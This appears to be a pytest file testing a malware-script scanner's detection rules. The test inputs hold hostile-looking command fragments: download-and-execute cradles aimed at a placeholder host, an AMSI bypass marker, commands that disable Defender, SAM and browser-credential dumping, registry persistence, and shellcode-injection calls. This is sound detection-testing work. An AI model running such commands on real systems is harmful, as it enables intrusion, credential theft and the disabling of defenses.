"""Model-level tests for SCR-001..023: positive, negative and threshold boundaries."""

from __future__ import annotations

import base64

import pytest
from tests.checks.scr._wp4 import check_outcome, child, text_ctx

from malscope.checks.scr import (
    scr_001_encoded_script as s001,
)
from malscope.checks.scr import (
    scr_002_ps_encoded_command as s002,
)
from malscope.checks.scr import (
    scr_003_dynamic_exec as s003,
)
from malscope.checks.scr import (
    scr_004_download_cradle as s004,
)
from malscope.checks.scr import (
    scr_005_download_execute as s005,
)
from malscope.checks.scr import (
    scr_006_lolbin_exec as s006,
)
from malscope.checks.scr import (
    scr_007_ps_hidden_flags as s007,
)
from malscope.checks.scr import (
    scr_008_amsi_etw_bypass as s008,
)
from malscope.checks.scr import (
    scr_009_reflection_load as s009,
)
from malscope.checks.scr import (
    scr_010_embedded_blob as s010,
)
from malscope.checks.scr import (
    scr_011_string_obfuscation as s011,
)
from malscope.checks.scr import (
    scr_012_persistence as s012,
)
from malscope.checks.scr import (
    scr_013_defense_tamper as s013,
)
from malscope.checks.scr import (
    scr_014_env_checks as s014,
)
from malscope.checks.scr import (
    scr_015_credential_harvest as s015,
)
from malscope.checks.scr import (
    scr_016_self_extract as s016,
)
from malscope.checks.scr import (
    scr_017_ps_memory_injection as s017,
)
from malscope.checks.scr import (
    scr_018_wsh_objects as s018,
)
from malscope.checks.scr import (
    scr_019_hta_hidden_window as s019,
)
from malscope.checks.scr import (
    scr_020_remote_scriptlet as s020,
)
from malscope.checks.scr import (
    scr_021_bat_self_hiding as s021,
)
from malscope.checks.scr import (
    scr_022_shell_tamper as s022,
)
from malscope.checks.scr import (
    scr_023_python_loader as s023,
)
from malscope.core.context import ScanSettings
from malscope.core.enums import EvidenceKind
from malscope.core.enums import Severity as Sev
from malscope.core.filetypes import FileType as T

URL = "http://payload.example.invalid/x"
ENC = base64.b64encode("Write-Output 'malscope-test'".encode("utf-16-le")).decode()
MZ_B64 = base64.b64encode(b"MZ" + b"\x00" * 300).decode()
TXT_B64 = base64.b64encode(b"Write-Output malscope-test " * 12).decode()
SHELLCODE = "[Byte[]] $buf = " + ",".join(["0x90"] * 100)
SHELLCODE_99 = "[Byte[]] $buf = " + ",".join(["0x90"] * 99)

CASES = [
    # SCR-001
    (s001.scr_encoded_script, T.VBE, "#@~^AAAAAA==abc==^#~@", Sev.MEDIUM),
    (s001.scr_encoded_script, T.TEXT, "#@~^AAAAAA== no end marker", None),
    (s001.scr_encoded_script, T.VBS, 'WScript.Echo "malscope-test"', None),
    # SCR-002
    (s002.scr_ps_encoded_command, T.CMDLINE, f"powershell.exe -enc {ENC}", Sev.HIGH),
    (s002.scr_ps_encoded_command, T.BAT, f"pwsh -EncodedCommand {ENC}", Sev.HIGH),
    (s002.scr_ps_encoded_command, T.BAT, "powershell -enc ABCDEFGHIJKLMNO", None),  # 15 < 16
    # SCR-003
    (s003.scr_dynamic_exec, T.PS1, "IEX $code", Sev.MEDIUM),
    (
        s003.scr_dynamic_exec,
        T.PS1,
        "IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a)))",
        Sev.HIGH,
    ),
    (s003.scr_dynamic_exec, T.JS, "var x = 1 + 2;", None),
    # SCR-004
    (
        s004.scr_download_cradle,
        T.PS1,
        f"(New-Object Net.WebClient).DownloadFile('{URL}','a')",
        Sev.MEDIUM,
    ),
    (
        s004.scr_download_cradle,
        T.PS1,
        f"$w.DownloadFile('{URL}', \"$env:APPDATA\\s.exe\")\n"
        'Start-Process "$env:APPDATA\\s.exe" -WindowStyle Hidden',
        Sev.HIGH,
    ),
    (
        s004.scr_download_cradle,
        T.PS1,
        f"iwr {URL} -OutFile a.exe\nsaps a.exe -wi h",
        Sev.HIGH,
    ),
    (
        s004.scr_download_cradle,
        T.VBS,
        'Set x = CreateObject("MSXML2.XMLHTTP")\nsh.Run "c:\\t\\a.exe", 0, False',
        Sev.HIGH,
    ),
    (  # installer pattern: visible msiexec stays medium
        s004.scr_download_cradle,
        T.PS1,
        f"Invoke-WebRequest -Uri '{URL}' -OutFile $i\n"
        'Start-Process -FilePath msiexec.exe -ArgumentList "/i $i /qn" -Wait',
        Sev.MEDIUM,
    ),
    (s004.scr_download_cradle, T.PS1, "Start-Process a.exe -WindowStyle Hidden", None),
    (  # managed deployment: hidden msiexec stays medium
        s004.scr_download_cradle,
        T.PS1,
        f"iwr {URL} -OutFile $m\n"
        "Start-Process msiexec -ArgumentList '/i $m /qn' -WindowStyle Hidden",
        Sev.MEDIUM,
    ),
    (  # evasion spellings still escalate
        s004.scr_download_cradle,
        T.PS1,
        f"iwr {URL} -OutFile $p\n$i.WindowStyle = 'Hidden'; Start-Process $p -WindowStyle:Hidden",
        Sev.HIGH,
    ),
    (  # WSH: third argument (bWaitOnReturn) is not the window style
        s004.scr_download_cradle,
        T.VBS,
        'Set x = CreateObject("MSXML2.XMLHTTP")\nWshShell.Run "notepad", 1, 0',
        Sev.MEDIUM,
    ),
    (  # Python .run(..., 0) is not WSH
        s004.scr_download_cradle,
        T.PY,
        f"import urllib.request\nurllib.request.urlopen('{URL}')\nsubprocess.run(['ls'], 0)",
        Sev.MEDIUM,
    ),
    (s004.scr_download_cradle, T.JS, "var x = new XMLHttpRequest();", None),
    (
        s004.scr_download_cradle,
        T.JS,
        'var a=new ActiveXObject("x"); var x = new XMLHttpRequest();',
        Sev.MEDIUM,
    ),
    # SCR-005
    (
        s005.scr_download_execute,
        T.PS1,
        f"IEX (New-Object Net.WebClient).DownloadString('{URL}')",
        Sev.CRITICAL,
    ),
    (s005.scr_download_execute, T.SH, f"curl -s {URL} | bash", Sev.CRITICAL),
    (s005.scr_download_execute, T.PS1, f"iwr {URL} -OutFile a.txt", None),
    (
        s005.scr_download_execute,
        T.VBS,
        'Sub Go()\nSet h = CreateObject("MSXML2.XMLHTTP")\ns.SaveToFile "a"\nsh.Run "a"\nEnd Sub',
        Sev.CRITICAL,
    ),
    # SCR-006
    (s006.scr_lolbin_exec, T.BAT, "rundll32.exe shell32.dll,Control_RunDLL", Sev.MEDIUM),
    (s006.scr_lolbin_exec, T.BAT, f"mshta.exe {URL}", Sev.HIGH),
    (s006.scr_lolbin_exec, T.BAT, "echo hello", None),
    # SCR-007 (boundary: 1 flag medium, 2 flags high)
    (s007.scr_ps_hidden_flags, T.CMDLINE, "powershell.exe -nop -c Write-Output x", Sev.MEDIUM),
    (
        s007.scr_ps_hidden_flags,
        T.CMDLINE,
        "powershell.exe -nop -w hidden -c Write-Output x",
        Sev.HIGH,
    ),
    (s007.scr_ps_hidden_flags, T.CMDLINE, "powershell.exe -c Write-Output x", None),
    # SCR-008
    (s008.scr_amsi_etw_bypass, T.PS1, "$k = @('AmsiUtils','amsiInitFailed')", Sev.CRITICAL),
    (s008.scr_amsi_etw_bypass, T.PS1, "Get-Process | Out-Null", None),
    # SCR-009
    (s009.scr_reflection_load, T.PS1, "[Reflection.Assembly]::Load($bytes)", Sev.MEDIUM),
    (
        s009.scr_reflection_load,
        T.PS1,
        "[Reflection.Assembly]::Load([Convert]::FromBase64String($b))",
        Sev.HIGH,
    ),
    (s009.scr_reflection_load, T.PS1, "Get-Date", None),
    # SCR-010 (low/medium/high by decode result)
    (s010.scr_embedded_blob, T.PS1, f"$x = [Convert]::FromBase64String('{MZ_B64}')", Sev.HIGH),
    (s010.scr_embedded_blob, T.PS1, f"$x = [Convert]::FromBase64String('{TXT_B64}')", Sev.MEDIUM),
    (s010.scr_embedded_blob, T.PS1, "$x = [Convert]::FromBase64String('" + "A" * 199 + "')", None),
    (s010.scr_embedded_blob, T.PS1, f"$x = '{MZ_B64}'", None),  # no decode call nearby
    # SCR-011
    (s011.scr_string_obfuscation, T.PS1, "$a = " + "+".join(["[char]65"] * 20), Sev.LOW),
    (s011.scr_string_obfuscation, T.PS1, "$a = " + "+".join(["[char]65"] * 19), None),
    (s011.scr_string_obfuscation, T.JS, "x" * 6000, None),  # (j) alone never counts
    # SCR-012..013
    (
        s012.scr_persistence,
        T.BAT,
        r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x",
        Sev.MEDIUM,
    ),
    (s012.scr_persistence, T.BAT, "echo hello", None),
    (s013.scr_defense_tamper, T.PS1, "Set-MpPreference -DisableRealtimeMonitoring $true", Sev.HIGH),
    (s013.scr_defense_tamper, T.PS1, "Get-MpPreference", None),
    # SCR-014 (boundary: 2 -> low, 3 -> medium)
    (s014.scr_env_checks, T.PS1, "Get-WmiObject Win32_BIOS\n$env:USERDOMAIN", Sev.LOW),
    (
        s014.scr_env_checks,
        T.PS1,
        "Get-WmiObject Win32_BIOS\n$env:USERDOMAIN\nStart-Sleep -s 600",
        Sev.MEDIUM,
    ),
    (s014.scr_env_checks, T.PS1, "Get-Date", None),
    # SCR-015
    (s015.scr_credential_harvest, T.BAT, r"reg save hklm\sam sam.hiv", Sev.HIGH),
    (
        s015.scr_credential_harvest,
        T.PS1,
        r"Copy-Item '\User Data\Default\Login Data' $env:TEMP",
        Sev.HIGH,
    ),
    (s015.scr_credential_harvest, T.PS1, r"Get-Item '\User Data\Default\Login Data'", None),
    # SCR-016
    (s016.scr_self_extract, T.BAT, 'more +5 "%~f0" > a.txt', Sev.MEDIUM),
    (
        s016.scr_self_extract,
        T.BAT,
        'more +5 "%~f0" > a.b64\ncertutil -decode a.b64 a.exe',
        Sev.HIGH,
    ),
    (s016.scr_self_extract, T.BAT, "echo hello", None),
    # SCR-017 (shellcode array boundary 99/100)
    (s017.scr_ps_memory_injection, T.PS1, SHELLCODE, Sev.MEDIUM),
    (s017.scr_ps_memory_injection, T.PS1, SHELLCODE_99, None),
    (
        s017.scr_ps_memory_injection,
        T.PS1,
        "VirtualAlloc\n[System.Runtime.InteropServices.Marshal]::Copy($a)\nCreateThread",
        Sev.HIGH,
    ),
    # SCR-018..019
    (s018.scr_wsh_objects, T.VBS, 'Set s = CreateObject("WScript.Shell")', Sev.LOW),
    (s018.scr_wsh_objects, T.VBS, 'Set s = CreateObject("ADODB.Connection")', None),
    (
        s019.scr_hta_hidden_window,
        T.HTA,
        '<hta:application windowstate="minimize" showintaskbar="no">',
        Sev.MEDIUM,
    ),
    (
        s019.scr_hta_hidden_window,
        T.HTA,
        "<hta:application id=x><script>self.close()</script>",
        None,
    ),
    # SCR-020
    (
        s020.scr_remote_scriptlet,
        T.WSF,
        f'<job><script language="JScript" src="{URL}"/></job>',
        Sev.HIGH,
    ),
    (
        s020.scr_remote_scriptlet,
        T.SCT,
        '<scriptlet><registration progid="x"/></scriptlet>',
        Sev.HIGH,
    ),
    (s020.scr_remote_scriptlet, T.HTML, f'<script src="{URL}"></script>', None),
    (
        s020.scr_remote_scriptlet,
        T.HTML,
        f'<script language="VBScript" src="{URL}"></script>',
        Sev.HIGH,
    ),
    # SCR-021
    (s021.scr_bat_self_hiding, T.BAT, 'del /f /q "%~f0"', Sev.LOW),
    (s021.scr_bat_self_hiding, T.BAT, 'start "" /min cmd /c "%~0"\ndel "%~f0"', Sev.MEDIUM),
    (s021.scr_bat_self_hiding, T.BAT, "echo hello", None),
    # SCR-022 (boundary: 1 indicator passes, 2 hit)
    (s022.scr_shell_tamper, T.SH, "history -c", None),
    (s022.scr_shell_tamper, T.SH, "history -c\nsetenforce 0", Sev.MEDIUM),
    # SCR-023
    (s023.scr_python_loader, T.PY, "exec(base64.b64decode(x))", Sev.MEDIUM),
    (
        s023.scr_python_loader,
        T.PY,
        "import ctypes\nctypes.windll.kernel32.VirtualAlloc(0)\nb = bytearray(b'')",
        Sev.HIGH,
    ),
    (s023.scr_python_loader, T.PY, "print('malscope-test')", None),
]


@pytest.mark.parametrize(("fn", "real_type", "text", "expected"), CASES)
def test_scr_cases(fn, real_type, text, expected) -> None:
    check_outcome(fn, text_ctx(real_type, text), expected)


def test_scr002_reports_decoded_text() -> None:
    out = s002.scr_ps_encoded_command(text_ctx(T.CMDLINE, f"powershell -enc {ENC}"))
    values = [e.value for e in out.drafts[0].evidence]
    assert any("malscope-test" in v for v in values)
    assert out.drafts[0].evidence[0].kind is EvidenceKind.STATIC_STRUCTURE  # cmdline field


def test_scr003_normalized_only_hit_is_decoded_string() -> None:
    ctx = text_ctx(T.PS1, "I`E`X $x", normalized="IEX $x")
    out = s003.scr_dynamic_exec(ctx)
    assert out.drafts[0].evidence[0].kind is EvidenceKind.DECODED_STRING


def test_scr005_installer_allowlist_selects_high() -> None:
    text = "iwr https://community.chocolatey.org/install.ps1 -UseBasicParsing | iex"
    ctx = text_ctx(
        T.PS1, text, settings=ScanSettings(installer_allowlist=("community.chocolatey.org",))
    )
    check_outcome(s005.scr_download_execute, ctx, Sev.HIGH)
    check_outcome(s005.scr_download_execute, text_ctx(T.PS1, text), Sev.CRITICAL)


def test_scr010_exec_child_escalates() -> None:
    ctx = text_ctx(
        T.PS1,
        f"$x = [Convert]::FromBase64String('{TXT_B64}')",
        children=(child(T.PE_EXE, decode=("base64",)),),
    )
    check_outcome(s010.scr_embedded_blob, ctx, Sev.HIGH)


def test_scr011_thresholds_and_html_bump() -> None:
    three = "\n".join(
        ["$a = " + "+".join(["[char]65"] * 20), "StrReverse(x)", '"{0}{1}" -f "a","b"']
    )
    check_outcome(s011.scr_string_obfuscation, text_ctx(T.PS1, three), Sev.MEDIUM)
    check_outcome(s011.scr_string_obfuscation, text_ctx(T.HTML_SCRIPT, three), Sev.LOW)
    jsobf = " ".join(f"_0x{i:04x}" for i in range(20)) + " a.push(a['shift']())"
    check_outcome(s011.scr_string_obfuscation, text_ctx(T.JS, jsobf), Sev.HIGH)


def test_scr021_utf16_bom_evidence() -> None:
    ctx = text_ctx(T.BAT, 'del "%~f0"', data=b"\xff\xfe")
    out = check_outcome(s021.scr_bat_self_hiding, ctx, Sev.LOW)
    assert any("UTF-16" in e.value for e in out.drafts[0].evidence)


def test_scr022_param_override() -> None:
    ctx = text_ctx(
        T.SH, "history -c", settings=ScanSettings(params={"SCR-022": {"min_indicators": 1}})
    )
    ctx.check_id = "SCR-022"
    check_outcome(s022.scr_shell_tamper, ctx, Sev.MEDIUM)


def test_redos_safety_large_input_is_fast() -> None:
    import time

    big = ("a" * 4000 + "\n") * 500 + "[" * 20000 + "=" * 20000
    start = time.monotonic()
    for fn in (
        s003.scr_dynamic_exec,
        s004.scr_download_cradle,
        s011.scr_string_obfuscation,
        s016.scr_self_extract,
    ):
        fn(text_ctx(T.PS1, big))
    assert time.monotonic() - start < 10


def test_scr004_hidden_run_scan_is_bounded() -> None:
    import time

    from malscope.checks.scr.scr_004_download_cradle import hidden_run

    for pad in (".Run " * 1_600_000, "Start-Process x " * 500_000):
        t0 = time.perf_counter()
        assert hidden_run(pad) is None
        assert time.perf_counter() - t0 < 1.5
